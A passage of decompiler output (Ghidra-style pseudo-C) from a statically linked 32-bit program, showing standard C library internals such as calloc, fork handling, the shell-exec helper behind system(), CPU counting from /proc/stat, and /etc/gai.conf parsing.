        goto LAB_08081d40;
      }
      goto LAB_08081e80;
    }
    local_24 = puVar2 + -2;
    if ((uVar3 & 4) == 0) {
      if (piVar4 != &DAT_08191740) goto LAB_08081fd1;
      if (in_GS_OFFSET[3] != 0) goto LAB_08081d24;
    }
    else {
      if (*(int **)((uint)local_24 & 0xfff00000) != piVar4) {
LAB_08081fd1:
        FUN_080691e0("!mem || chunk_is_mmapped (mem2chunk (mem)) || av == arena_for_chunk (mem2chunk (mem))"
                     ,"malloc.c",0xe66,"__libc_calloc2");
      }
      if ((in_GS_OFFSET[3] != 0) && (piVar4 != (int *)0x0)) {
        LOCK();
        iVar1 = *piVar4;
        *piVar4 = 0;
        UNLOCK();
        if (iVar1 < 2) goto LAB_08081eda;
        goto LAB_08081f60;
      }
    }
  }
  uVar3 = uVar3 & 0xfffffff8;
  param_1 = uVar3;
  if (DAT_081a1004 == 0) {
    if (uVar6 <= uVar3) {
      param_1 = uVar6;
    }
    if (piVar7 != local_24) {
      param_1 = uVar3;
    }
  }
  param_1 = param_1 - 4;
  uVar6 = param_1 >> 2;
  if (param_1 < 0x28) {
    *puVar2 = 0;
    puVar2[1] = 0;
    puVar2[2] = 0;
    puVar2[uVar6 - 2] = 0;
    puVar2[uVar6 - 1] = 0;
    if (uVar6 < 6) {
      return puVar2;
    }
    puVar2[3] = 0;
    puVar2[4] = 0;
    puVar2[uVar6 - 4] = 0;
    puVar2[uVar6 - 3] = 0;
    return puVar2;
  }
LAB_08081f44:
  puVar2 = (undefined4 *)thunk_FUN_08084130(puVar2,0,param_1);
  return puVar2;
}

// ---- FUN_0808fff0 @ 0808fff0 ----
void __regparm3 FUN_0808fff0(undefined4 param_1,int *param_2,undefined4 param_3)

{
  undefined1 *puVar1;
  int iVar2;
  uint uVar3;
  char *pcVar4;
  undefined1 *puVar5;
  undefined1 *puVar7;
  char **ppcVar8;
  int in_GS_OFFSET;
  undefined1 auStack_3c [4];
  undefined4 local_38;
  int local_34;
  char *local_30;
  char *local_2c;
  undefined4 local_28;
  undefined4 local_24;
  int local_20;
  undefined4 uStack_14;
  undefined1 *puVar6;
  
  uStack_14 = 0x8090001;
  puVar5 = auStack_3c;
  puVar7 = auStack_3c;
  puVar6 = auStack_3c;
  local_20 = *(int *)(in_GS_OFFSET + 0x14);
  iVar2 = 0;
  if (*param_2 != 0) {
    do {
      iVar2 = iVar2 + 1;
    } while (param_2[iVar2] != 0);
    if (iVar2 != 1) {
      local_34 = iVar2 * 4;
      puVar1 = auStack_3c;
      while (puVar6 != auStack_3c + -(local_34 + 0x17U & 0xfffff000)) {
        puVar5 = puVar1 + -0x1000;
        *(undefined4 *)(puVar1 + -4) = *(undefined4 *)(puVar1 + -4);
        puVar6 = puVar1 + -0x1000;
        puVar1 = puVar1 + -0x1000;
      }
      uVar3 = local_34 + 0x17U & 0xff0;
      iVar2 = -uVar3;
      ppcVar8 = (char **)(puVar5 + iVar2);
      puVar7 = puVar5 + iVar2;
      if (uVar3 != 0) {
        *(undefined4 *)(puVar5 + -4) = *(undefined4 *)(puVar5 + -4);
      }
      local_30 = "/bin/sh";
      *(undefined4 *)(((uint)(puVar5 + iVar2 + 3) >> 2) * 4 + 4) = param_1;
      *(char **)(((uint)(puVar5 + iVar2 + 3) >> 2) * 4) = "/bin/sh";
      *(int *)(puVar5 + iVar2 + -8) = local_34;
      *(int **)(puVar5 + iVar2 + -0xc) = param_2 + 1;
      *(undefined1 **)(puVar5 + iVar2 + -0x10) = puVar5 + iVar2 + 8;
      *(undefined4 *)(puVar5 + iVar2 + -0x14) = 0x80900b2;
      local_38 = param_3;
      FUN_0808e400();
      pcVar4 = local_30;
      param_3 = local_38;
      goto LAB_080900d6;
    }
  }
  pcVar4 = "/bin/sh";
  ppcVar8 = &local_2c;
  local_24 = 0;
  local_2c = pcVar4;
  local_28 = param_1;
LAB_080900d6:
  *(undefined4 *)(puVar7 + -8) = param_3;
  *(char ***)(puVar7 + -0xc) = ppcVar8;
  *(char **)(puVar7 + -0x10) = pcVar4;
  *(undefined4 *)(puVar7 + -0x14) = 0x80900e1;
  FUN_0808ffc0();
  if (local_20 != *(int *)(in_GS_OFFSET + 0x14)) {
    *(undefined **)(puVar7 + -4) = &UNK_080900fd;
    FUN_08096780();
  }
  return;
}

// ---- FUN_08090480 @ 08090480 ----
int FUN_08090480(void)

{
  undefined4 **ppuVar1;
  int *piVar2;
  int iVar3;
  int iVar4;
  uint *puVar5;
  uint uVar6;
  undefined4 **ppuVar7;
  undefined4 **ppuVar8;
  undefined4 *puVar9;
  undefined4 **ppuVar10;
  int *in_GS_OFFSET;
  bool bVar11;
  byte bVar12;
  undefined8 uVar13;
  undefined4 local_bc;
  undefined1 local_9c [124];
  int local_20;
  undefined4 uStack_14;
  
  bVar12 = 0;
  uStack_14 = 0x809048f;
  local_20 = in_GS_OFFSET[5];
  iVar3 = in_GS_OFFSET[3];
  bVar11 = iVar3 != 0;
  uVar13 = FUN_08090df0(bVar11);
  if (iVar3 == 0) {
    iVar3 = FUN_080d4b90();
    if (iVar3 != 0) {
      iVar4 = *in_GS_OFFSET;
      local_bc = *(undefined4 *)(iVar4 + -0x10);
LAB_080907e3:
      FUN_08090fc0(2,bVar11,uVar13);
      if (iVar3 < 0) {
        *(undefined4 *)(iVar4 + -0x10) = local_bc;
      }
      goto LAB_08090803;
    }
    DAT_081a0f80 = DAT_081a0f80 + 4;
  }
  else {
    FUN_080dd2e0(local_9c);
    FUN_080c9a50();
    FUN_08079550();
    FUN_08082030();
    iVar3 = FUN_080d4b90();
    if (iVar3 != 0) {
      iVar4 = *in_GS_OFFSET;
      local_bc = *(undefined4 *)(iVar4 + -0x10);
      FUN_080820d0();
      FUN_080795f0();
      FUN_080c9af0();
      goto LAB_080907e3;
    }
    DAT_081a0f80 = DAT_081a0f80 + 4;
    DAT_08191698 = 1;
    DAT_081a1794 = 0;
    DAT_081a0fa0 = 0;
    FUN_080b1580();
    FUN_08069680();
    FUN_08082160();
    for (iVar3 = FUN_08079500(); iVar4 = FUN_08079520(), iVar3 != iVar4; iVar3 = FUN_08079530(iVar3)
        ) {
      puVar5 = (uint *)FUN_08079540(iVar3);
      if ((*puVar5 & 0x8000) == 0) {
        iVar4 = FUN_08079540(iVar3);
        puVar9 = *(undefined4 **)(iVar4 + 0x48);
        *puVar9 = 0;
        puVar9[1] = 0;
        puVar9[2] = 0;
      }
    }
    FUN_08079680();
    FUN_080c9b80();
    FUN_080dd370(local_9c);
  }
  DAT_08191ba8 = 0;
  DAT_08191bac = 0;
  DAT_08191bb0 = 0;
  DAT_08191bb4 = 1;
  DAT_08191bb8 = 0;
  DAT_08191bbc = 0;
  DAT_08191b78 = 0;
  DAT_08191b7c = 0;
  DAT_08191b80 = 0;
  DAT_08191b84 = 1;
  DAT_08191b88 = 0;
  DAT_08191b8c = 0;
  ppuVar1 = (undefined4 **)in_GS_OFFSET[2];
  if (DAT_081a1798 != 0) {
    ppuVar10 = (undefined4 **)(DAT_081a1798 & 0xfffffffe);
    if ((DAT_081a1798 & 1) == 0) {
      puVar9 = *ppuVar10;
      piVar2 = ppuVar10[1];
      puVar9[1] = piVar2;
      *piVar2 = (int)puVar9;
    }
    else {
      ppuVar8 = &DAT_081a17b0;
      ppuVar7 = (undefined4 **)DAT_081a17b0[1];
      puVar9 = DAT_081a17b0;
      if (ppuVar7 == &DAT_081a17b0) {
        ppuVar8 = &DAT_081a17a0;
        ppuVar7 = (undefined4 **)DAT_081a17a0[1];
        puVar9 = DAT_081a17a0;
        if (ppuVar7 == &DAT_081a17a0) goto LAB_0809094e;
      }
      if (ppuVar10 != ppuVar7) {
        FUN_080691e0("l->next->prev == elem","../sysdeps/nptl/fork.h",0x55,"reclaim_stacks");
      }
      *ppuVar10 = puVar9;
      ppuVar10[1] = ppuVar8;
      *ppuVar8 = ppuVar10;
    }
LAB_0809094e:
    DAT_081a1798 = 0;
  }
  ppuVar10 = (undefined4 **)DAT_081a17b0;
  if ((undefined4 **)DAT_081a17b0 == &DAT_081a17b0) {
    ppuVar10 = (undefined4 **)DAT_081a17a8;
    if ((undefined4 **)DAT_081a17a8 != &DAT_081a17a8) goto LAB_08090600;
  }
  else {
    do {
      if (ppuVar1 != ppuVar10 + -0x18) {
        ppuVar10[2] = (undefined4 *)0x0;
        DAT_081a179c = DAT_081a179c + (int)ppuVar10[0x83];
        if (*(char *)(ppuVar10 + 0x6a) != '\0') {
          ppuVar10[10] = (undefined4 *)0x0;
          ppuVar7 = ppuVar10 + 0x4b;
          ppuVar10[0x49] = (undefined4 *)0x0;
          puVar9 = (undefined4 *)((uint)(ppuVar10 + 0xb) & 0xfffffffc);
          for (uVar6 = (uint)((int)ppuVar10 + (0x128 - (int)((uint)(ppuVar10 + 0xb) & 0xfffffffc)))
                       >> 2; uVar6 != 0; uVar6 = uVar6 - 1) {
            *puVar9 = 0;
            puVar9 = puVar9 + (uint)bVar12 * -2 + 1;
          }
          *(undefined1 *)(ppuVar10 + 0x6a) = 0;
          do {
            puVar9 = *ppuVar7;
            if (puVar9 != (undefined4 *)0x0) {
              *puVar9 = 0;
              puVar9[0x3f] = 0;
              uVar6 = (uint)((int)puVar9 + (0x100 - (int)((uint)(puVar9 + 1) & 0xfffffffc))) >> 2;
              puVar9 = (undefined4 *)((uint)(puVar9 + 1) & 0xfffffffc);
              for (; uVar6 != 0; uVar6 = uVar6 - 1) {
                *puVar9 = 0;
                puVar9 = puVar9 + (uint)bVar12 * -2 + 1;
              }
              *(undefined1 *)(ppuVar10 + 0x6a) = 1;
            }
            ppuVar7 = ppuVar7 + 1;
          } while (ppuVar10 + 0x6a != ppuVar7);
        }
        FUN_080b1560(ppuVar10 + -0x18);
      }
      ppuVar10 = (undefined4 **)*ppuVar10;
    } while (ppuVar10 != &DAT_081a17b0);
    ppuVar10 = (undefined4 **)DAT_081a17a8;
    if ((undefined4 **)DAT_081a17a8 != &DAT_081a17a8) {
LAB_08090600:
      do {
        if (ppuVar1 != ppuVar10 + -0x18) {
          FUN_080b1560(ppuVar10 + -0x18);
        }
        ppuVar10 = (undefined4 **)*ppuVar10;
      } while (ppuVar10 != &DAT_081a17a8);
    }
    if ((undefined4 **)DAT_081a17b0 != &DAT_081a17b0) {
      DAT_081a17b0[1] = &DAT_081a17a0;
      *DAT_081a17b4 = DAT_081a17a0;
      DAT_081a17a0[1] = DAT_081a17b4;
      DAT_081a17a0 = DAT_081a17b0;
    }
  }
  puVar9 = ppuVar1[0x18];
  piVar2 = ppuVar1[0x19];
  puVar9[1] = piVar2;
  *piVar2 = (int)puVar9;
  DAT_081a17ac = &DAT_081a17a8;
  DAT_081a17b4 = &DAT_081a17b0;
  DAT_081a17b0 = &DAT_081a17b0;
  DAT_081a17a8 = &DAT_081a17a8;
  if (in_GS_OFFSET[0x83] == 2) {
    DAT_081a17a8 = ppuVar1 + 0x18;
    ppuVar1[0x18] = &DAT_081a17a8;
    ppuVar1[0x19] = &DAT_081a17a8;
    DAT_081a17ac = DAT_081a17a8;
  }
  else {
    DAT_081a17b0 = ppuVar1 + 0x18;
    ppuVar1[0x18] = &DAT_081a17b0;
    ppuVar1[0x19] = &DAT_081a17b0;
    DAT_081a17b4 = DAT_081a17b0;
  }
  iVar3 = 0;
  FUN_08090fc0(1,bVar11,uVar13);
LAB_08090803:
  if (local_20 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return iVar3;
}

// ---- FUN_08090a80 @ 08090a80 ----
undefined4 FUN_08090a80(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  uint uVar2;
  char cVar3;
  undefined4 *puVar4;
  int iVar5;
  int iVar6;
  bool bVar7;
  
  LOCK();
  bVar7 = DAT_081a1040 == 0;
  if (bVar7) {
    DAT_081a1040 = 1;
  }
  UNLOCK();
  if (!bVar7) {
    FUN_0807a160(&DAT_081a1040);
  }
  if (DAT_081a1048 == 0 && DAT_081a104c == 0) {
    DAT_081a1060 = 0;
    DAT_081a1064 = 0x30;
    DAT_081a1068 = &DAT_081a106c;
LAB_08090ad2:
    puVar4 = DAT_081a1068 + DAT_081a1060 * 6;
  }
  else {
    if (DAT_081a1064 == -1) goto LAB_08090be0;
    if (DAT_081a1060 != DAT_081a1064) goto LAB_08090ad2;
    cVar3 = FUN_080cec20(&DAT_081a1060,&DAT_081a106c,0x18);
    if (cVar3 == '\0') {
      if (DAT_081a1068 != &DAT_081a106c) {
        FUN_08082ae0(DAT_081a1068);
      }
      DAT_081a1068 = &DAT_081a106c;
      DAT_081a1060 = 0;
      DAT_081a1064 = -1;
      goto LAB_08090be0;
    }
    puVar4 = DAT_081a1068 + DAT_081a1060 * 6;
  }
  uVar2 = DAT_081a104c;
  DAT_081a1060 = DAT_081a1060 + 1;
  if (puVar4 != (undefined4 *)0x0) {
    *puVar4 = param_1;
    puVar4[1] = param_2;
    puVar4[2] = param_3;
    puVar4[3] = param_4;
    iVar6 = DAT_081a1048 + 1;
    iVar5 = uVar2 + (0xfffffffe < DAT_081a1048);
    if (CARRY4(uVar2,(uint)(0xfffffffe < DAT_081a1048))) {
      FUN_08073de0("fork handler counter overflow");
    }
    puVar4[4] = iVar6;
    puVar4[5] = iVar5;
    iVar1 = DAT_081a1040;
    LOCK();
    DAT_081a1040 = 0;
    UNLOCK();
    DAT_081a1048 = iVar6;
    DAT_081a104c = iVar5;
    if (1 < iVar1) {
      FUN_0807a240(&DAT_081a1040);
    }
    return 0;
  }
LAB_08090be0:
  iVar5 = DAT_081a1040;
  LOCK();
  DAT_081a1040 = 0;
  UNLOCK();
  if (1 < iVar5) {
    FUN_0807a240(&DAT_081a1040);
  }
  return 0xc;
}

// ---- FUN_08094650 @ 08094650 ----
int FUN_08094650(void)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  int in_GS_OFFSET;
  int *local_424 [257];
  int local_20 [3];
  undefined4 uStack_14;
  
  iVar3 = 0;
  uStack_14 = 0x809465b;
  local_20[0] = *(int *)(in_GS_OFFSET + 0x14);
  local_424[0] = local_20;
  iVar1 = FUN_08093d70("/proc/stat",0x80000);
  if (iVar1 != -1) {
    iVar3 = 0;
    while( true ) {
      pcVar2 = (char *)FUN_08094340(local_424,local_20);
      if ((((pcVar2 == (char *)0x0) || (*pcVar2 != 'c')) || (pcVar2[1] != 'p')) ||
         (pcVar2[2] != 'u')) break;
      iVar3 = iVar3 + (uint)((int)pcVar2[3] - 0x30U < 10);
    }
    FUN_08093a90(iVar1);
  }
  if (local_20[0] == *(int *)(in_GS_OFFSET + 0x14)) {
    return iVar3;
  }
  FUN_08096780();
}

// ---- FUN_08095240 @ 08095240 ----
int FUN_08095240(int param_1,undefined4 param_2,int param_3,undefined4 param_4)

{
  undefined1 *puVar1;
  byte bVar2;
  code *pcVar3;
  bool bVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 uVar7;
  int iVar8;
  uint uVar9;
  undefined1 *puVar10;
  char *pcVar11;
  undefined1 *puVar12;
  int *in_GS_OFFSET;
  undefined8 uVar13;
  undefined1 auStack_440 [16];
  ushort uStack_430;
  byte bStack_42d;
  int iStack_40;
  undefined4 uStack_34;
  undefined4 uStack_30;
  undefined4 uStack_2c;
  int iStack_1c;
  char cStack_18;
  
  uVar5 = param_4;
  iVar6 = -0x16;
  if ((param_1 == 0) || (param_3 == 0)) {
code_r0x080a2ed4:
    *(undefined4 *)((int)register0x00000010 + -4) = 0x80a2ed9;
    *(int *)(*in_GS_OFFSET + -0x10) = -iVar6;
    return -1;
  }
  pcVar3 = (code *)swi(0x80);
  uVar13 = (*pcVar3)();
  iVar6 = (int)uVar13;
  if (iVar6 != 0) {
    register0x00000010 = (BADSPACEBASE *)&param_1;
    if (-1 < iVar6) {
      return iVar6;
    }
    goto code_r0x080a2ed4;
  }
  uVar7 = (*(code *)((ulonglong)uVar13 >> 0x20))();
  (*(code *)in_GS_OFFSET[4])();
  uStack_2c = uVar5;
  uStack_34 = 0x80952ad;
  iStack_40 = in_GS_OFFSET[5];
  uStack_30 = uVar7;
  iVar6 = FUN_08093d70("/proc/self/fd/",0x10000,0);
  if (iVar6 == -1) {
    if ((*(int *)(*in_GS_OFFSET + -0x10) - 0x17U < 2 || *(int *)(*in_GS_OFFSET + -0x10) == 0xc) &&
       (cStack_18 != '\0')) {
      iVar6 = iStack_1c;
      if (iStack_1c != 0x7fffffff) {
        while (iVar8 = FUN_08093a40(iVar6), iVar8 != 0) {
          if (((iVar8 == -1) && (*(int *)(*in_GS_OFFSET + -0x10) != 9)) ||
             (iVar6 = iVar6 + 1, iVar6 == 0x7fffffff)) break;
        }
      }
      iVar6 = FUN_08093d70("/proc/self/fd/",0x10000,0);
      if (iVar6 != -1) goto LAB_080952f8;
    }
    iVar8 = 0;
  }
  else {
LAB_080952f8:
LAB_08095300:
    do {
      iVar8 = FUN_080d4a20(iVar6,auStack_440,0x400);
      if (iVar8 == -1) break;
      if (iVar8 == 0) {
        iVar8 = 1;
        goto LAB_080953f6;
      }
      puVar1 = auStack_440 + iVar8;
      bVar4 = false;
      puVar12 = auStack_440 + uStack_430;
      puVar10 = auStack_440;
      bVar2 = bStack_42d;
      if (bStack_42d == 0x2e) goto LAB_080953b2;
      while( true ) {
        uVar9 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar11 = puVar10 + 0x13;
          iVar8 = 0;
          do {
            pcVar11 = pcVar11 + 1;
            iVar8 = (int)(char)((char)uVar9 + -0x30) + iVar8 * 10;
            uVar9 = (uint)*pcVar11;
          } while (uVar9 - 0x30 < 10);
        }
        else {
          iVar8 = 0;
        }
        if (iVar6 == iVar8) goto LAB_080953b2;
        if (iVar8 < iStack_1c) goto LAB_080953b2;
        FUN_08093a40(iVar8);
        if (puVar1 == puVar12) break;
        bVar4 = true;
        puVar10 = puVar12;
        while( true ) {
          puVar12 = puVar10 + *(ushort *)(puVar10 + 0x10);
          bVar2 = puVar10[0x13];
          if (puVar10[0x13] != 0x2e) break;
LAB_080953b2:
          puVar10 = puVar12;
          if (puVar1 == puVar12) {
            if (bVar4) goto LAB_080953d8;
            goto LAB_08095300;
          }
        }
      }
LAB_080953d8:
      iVar8 = FUN_08093310(iVar6,0,0);
    } while (-1 < iVar8);
    iVar8 = 0;
LAB_080953f6:
    FUN_08093a40(iVar6);
  }
  if (iStack_40 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return iVar8;
}

// ---- FUN_0809527d @ 0809527d ----
undefined4 __regparm3 FUN_0809527d(undefined4 param_1,code *param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  bool bVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  uint uVar7;
  undefined1 *puVar8;
  char *pcVar9;
  undefined1 *puVar10;
  int *in_GS_OFFSET;
  undefined1 auStack_430 [16];
  ushort uStack_420;
  byte bStack_41d;
  int iStack_30;
  undefined4 uStack_24;
  undefined4 uStack_20;
  int iStack_c;
  char cStack_8;
  
  uVar4 = (*param_2)();
  (*(code *)in_GS_OFFSET[4])();
  uStack_24 = 0x80952ad;
  iStack_30 = in_GS_OFFSET[5];
  uStack_20 = uVar4;
  iVar5 = FUN_08093d70("/proc/self/fd/",0x10000,0);
  if (iVar5 == -1) {
    if ((*(int *)(*in_GS_OFFSET + -0x10) - 0x17U < 2 || *(int *)(*in_GS_OFFSET + -0x10) == 0xc) &&
       (cStack_8 != '\0')) {
      iVar5 = iStack_c;
      if (iStack_c != 0x7fffffff) {
        while (iVar6 = FUN_08093a40(iVar5), iVar6 != 0) {
          if (((iVar6 == -1) && (*(int *)(*in_GS_OFFSET + -0x10) != 9)) ||
             (iVar5 = iVar5 + 1, iVar5 == 0x7fffffff)) break;
        }
      }
      iVar5 = FUN_08093d70("/proc/self/fd/",0x10000,0);
      if (iVar5 != -1) goto LAB_080952f8;
    }
    uVar4 = 0;
  }
  else {
LAB_080952f8:
LAB_08095300:
    do {
      iVar6 = FUN_080d4a20(iVar5,auStack_430,0x400);
      if (iVar6 == -1) break;
      if (iVar6 == 0) {
        uVar4 = 1;
        goto LAB_080953f6;
      }
      puVar1 = auStack_430 + iVar6;
      bVar3 = false;
      puVar10 = auStack_430 + uStack_420;
      puVar8 = auStack_430;
      bVar2 = bStack_41d;
      if (bStack_41d == 0x2e) goto LAB_080953b2;
      while( true ) {
        uVar7 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar9 = puVar8 + 0x13;
          iVar6 = 0;
          do {
            pcVar9 = pcVar9 + 1;
            iVar6 = (int)(char)((char)uVar7 + -0x30) + iVar6 * 10;
            uVar7 = (uint)*pcVar9;
          } while (uVar7 - 0x30 < 10);
        }
        else {
          iVar6 = 0;
        }
        if (iVar5 == iVar6) goto LAB_080953b2;
        if (iVar6 < iStack_c) goto LAB_080953b2;
        FUN_08093a40(iVar6);
        if (puVar1 == puVar10) break;
        bVar3 = true;
        puVar8 = puVar10;
        while( true ) {
          puVar10 = puVar8 + *(ushort *)(puVar8 + 0x10);
          bVar2 = puVar8[0x13];
          if (puVar8[0x13] != 0x2e) break;
LAB_080953b2:
          puVar8 = puVar10;
          if (puVar1 == puVar10) {
            if (bVar3) goto LAB_080953d8;
            goto LAB_08095300;
          }
        }
      }
LAB_080953d8:
      iVar6 = FUN_08093310(iVar5,0,0);
    } while (-1 < iVar6);
    uVar4 = 0;
LAB_080953f6:
    FUN_08093a40(iVar5);
  }
  if (iStack_30 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return uVar4;
}

// ---- FUN_080952a0 @ 080952a0 ----
undefined4 FUN_080952a0(int param_1,char param_2)

{
  undefined1 *puVar1;
  byte bVar2;
  bool bVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined1 *puVar7;
  char *pcVar8;
  undefined1 *puVar9;
  undefined4 uVar10;
  int *in_GS_OFFSET;
  undefined1 local_420 [16];
  ushort local_410;
  byte local_40d;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x80952ad;
  local_20 = in_GS_OFFSET[5];
  iVar4 = FUN_08093d70("/proc/self/fd/",0x10000,0);
  if (iVar4 == -1) {
    if ((*(int *)(*in_GS_OFFSET + -0x10) - 0x17U < 2 || *(int *)(*in_GS_OFFSET + -0x10) == 0xc) &&
       (param_2 != '\0')) {
      iVar4 = param_1;
      if (param_1 != 0x7fffffff) {
        while (iVar5 = FUN_08093a40(iVar4), iVar5 != 0) {
          if (((iVar5 == -1) && (*(int *)(*in_GS_OFFSET + -0x10) != 9)) ||
             (iVar4 = iVar4 + 1, iVar4 == 0x7fffffff)) break;
        }
      }
      iVar4 = FUN_08093d70("/proc/self/fd/",0x10000,0);
      if (iVar4 != -1) goto LAB_080952f8;
    }
    uVar10 = 0;
  }
  else {
LAB_080952f8:
LAB_08095300:
    do {
      iVar5 = FUN_080d4a20(iVar4,local_420,0x400);
      if (iVar5 == -1) break;
      if (iVar5 == 0) {
        uVar10 = 1;
        goto LAB_080953f6;
      }
      puVar1 = local_420 + iVar5;
      bVar3 = false;
      puVar9 = local_420 + local_410;
      puVar7 = local_420;
      bVar2 = local_40d;
      if (local_40d == 0x2e) goto LAB_080953b2;
      while( true ) {
        uVar6 = (uint)bVar2;
        if ((int)(char)bVar2 - 0x30U < 10) {
          pcVar8 = puVar7 + 0x13;
          iVar5 = 0;
          do {
            pcVar8 = pcVar8 + 1;
            iVar5 = (int)(char)((char)uVar6 + -0x30) + iVar5 * 10;
            uVar6 = (uint)*pcVar8;
          } while (uVar6 - 0x30 < 10);
        }
        else {
          iVar5 = 0;
        }
        if (iVar4 == iVar5) goto LAB_080953b2;
        if (iVar5 < param_1) goto LAB_080953b2;
        FUN_08093a40(iVar5);
        if (puVar1 == puVar9) break;
        bVar3 = true;
        puVar7 = puVar9;
        while( true ) {
          puVar9 = puVar7 + *(ushort *)(puVar7 + 0x10);
          bVar2 = puVar7[0x13];
          if (puVar7[0x13] != 0x2e) break;
LAB_080953b2:
          puVar7 = puVar9;
          if (puVar1 == puVar9) {
            if (bVar3) goto LAB_080953d8;
            goto LAB_08095300;
          }
        }
      }
LAB_080953d8:
      iVar5 = FUN_08093310(iVar4,0,0);
    } while (-1 < iVar5);
    uVar10 = 0;
LAB_080953f6:
    FUN_08093a40(iVar4);
  }
  if (local_20 != in_GS_OFFSET[5]) {
    FUN_08096780();
  }
  return uVar10;
}

// ---- FUN_08097c20 @ 08097c20 ----
void FUN_08097c20(int param_1,int param_2)

{
  thunk_FUN_080840e0(param_1 + 8,param_2 + 8,0x10);
  return;
}

// ---- FUN_08098c60 @ 08098c60 ----
void FUN_08098c60(void)

{
  byte bVar1;
  ushort uVar2;
  undefined *puVar3;
  char cVar4;
  uint *puVar5;
  undefined4 uVar6;
  int iVar7;
  undefined1 *puVar8;
  ushort *puVar9;
  undefined *puVar10;
  uint *puVar11;
  uint uVar12;
  uint *puVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  char *pcVar17;
  char *pcVar18;
  char *pcVar19;
  char *pcVar20;
  int *in_GS_OFFSET;
  bool bVar21;
  int local_e8;
  int local_dc;
  uint *local_d8;
  char *local_ac;
  undefined4 local_a8;
  char *local_a4;
  char *local_a0;
  undefined1 local_9c [76];
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  int local_30;
  int local_2c;
  int local_28;
  uint local_24;
  int local_20;
  undefined4 uStack_14;
  
  uStack_14 = 0x8098c6d;
  local_20 = in_GS_OFFSET[5];
  puVar5 = (uint *)FUN_08073250("/etc/gai.conf",&DAT_08144e71);
  if (puVar5 != (uint *)0x0) {
    uVar6 = FUN_080cd310(puVar5);
    iVar7 = FUN_08092c50(uVar6,local_9c);
    if (iVar7 == 0) {
      local_a8 = 0;
      local_ac = (char *)0x0;
      uVar14 = *puVar5;
      *puVar5 = uVar14 | 0x8000;
      if ((uVar14 & 0x10) == 0) {
        bVar21 = false;
        local_dc = 0;
        local_d8 = (uint *)0x0;
LAB_08098d60:
        iVar7 = FUN_080c4140(&local_ac,&local_a8,puVar5);
        pcVar19 = local_ac;
        if (iVar7 < 1) goto LAB_08098f71;
        puVar8 = (undefined1 *)thunk_FUN_080841d0(local_ac,0x23);
        if (puVar8 != (undefined1 *)0x0) {
          *puVar8 = 0;
          pcVar19 = local_ac;
        }
        cVar4 = *pcVar19;
        puVar9 = *(ushort **)(*in_GS_OFFSET + -0x2c);
        uVar2 = puVar9[cVar4];
        while ((uVar2 & 0x2000) != 0) {
          pcVar19 = pcVar19 + 1;
          cVar4 = *pcVar19;
          uVar2 = puVar9[cVar4];
        }
        pcVar20 = pcVar19;
        if (cVar4 != '\0') {
          while ((uVar2 & 0x2000) == 0) {
            iVar7 = (int)pcVar20[1];
            if (pcVar20[1] == '\0') {
              uVar2 = *puVar9;
              local_e8 = (int)(pcVar20 + 1) - (int)pcVar19;
              goto LAB_08098e22;
            }
            pcVar20 = pcVar20 + 1;
            uVar2 = puVar9[iVar7];
          }
          *pcVar20 = '\0';
          local_e8 = (int)pcVar20 - (int)pcVar19;
          iVar7 = (int)pcVar20[1];
          puVar9 = *(ushort **)(*in_GS_OFFSET + -0x2c);
          uVar2 = puVar9[iVar7];
LAB_08098e22:
          pcVar20 = pcVar20 + 1;
          if ((uVar2 & 0x2000) != 0) {
            do {
              pcVar20 = pcVar20 + 1;
              iVar7 = (int)*pcVar20;
            } while ((*(byte *)((int)puVar9 + iVar7 * 2 + 1) & 0x20) != 0);
          }
          pcVar18 = pcVar20;
          if ((char)iVar7 != '\0') {
            do {
              pcVar17 = pcVar18;
              if ((*(byte *)((int)puVar9 + iVar7 * 2 + 1) & 0x20) != 0) {
                if (pcVar17 == pcVar19) goto LAB_08098f60;
                iVar7 = *in_GS_OFFSET;
                *pcVar17 = '\0';
                puVar9 = *(ushort **)(iVar7 + -0x2c);
                cVar4 = pcVar17[1];
                goto LAB_08098e95;
              }
              iVar7 = (int)pcVar17[1];
              pcVar18 = pcVar17 + 1;
            } while (pcVar17[1] != '\0');
            cVar4 = '\0';
            if (pcVar17 + 1 != pcVar19) {
LAB_08098e95:
              pcVar17 = pcVar17 + 1;
              iVar7 = (int)cVar4;
              bVar1 = *(byte *)((int)puVar9 + iVar7 * 2 + 1);
              goto joined_r0x08098e9d;
            }
            bVar1 = (byte)*puVar5;
            goto joined_r0x080991c3;
          }
          if (pcVar20 != pcVar19) {
            pcVar17 = pcVar20;
            if ((*puVar9 & 0x2000) != 0) {
              do {
                pcVar17 = pcVar17 + 1;
                cVar4 = *pcVar17;
                iVar7 = (int)cVar4;
                bVar1 = *(byte *)((int)puVar9 + iVar7 * 2 + 1);
joined_r0x08098e9d:
                pcVar18 = pcVar17;
              } while ((bVar1 & 0x20) != 0);
              while ((cVar4 != '\0' && ((*(byte *)((int)puVar9 + iVar7 * 2 + 1) & 0x20) == 0))) {
                cVar4 = pcVar18[1];
                iVar7 = (int)cVar4;
                pcVar18 = pcVar18 + 1;
              }
            }
            *pcVar18 = '\0';
            if (local_e8 == 7) {
              iVar7 = thunk_FUN_08084380(pcVar19,"scopev4");
              if (iVar7 == 0) {
                *(undefined4 *)(*in_GS_OFFSET + -0x10) = 0;
                puVar8 = (undefined1 *)thunk_FUN_080841d0(pcVar20,0x2f);
                if (puVar8 == (undefined1 *)0x0) {
                  local_a4 = (char *)0x0;
                }
                else {
                  local_a4 = puVar8 + 1;
                  *puVar8 = 0;
                }
                iVar7 = FUN_080d85d0(10,pcVar20,&local_30);
                pcVar19 = local_a4;
                if (iVar7 == 0) {
                  iVar7 = FUN_080d85d0(2,pcVar20,&local_24);
                  pcVar19 = local_a4;
                  if (iVar7 != 0) {
                    if (local_a4 == (char *)0x0) {
                      uVar14 = 0x20;
                    }
                    else {
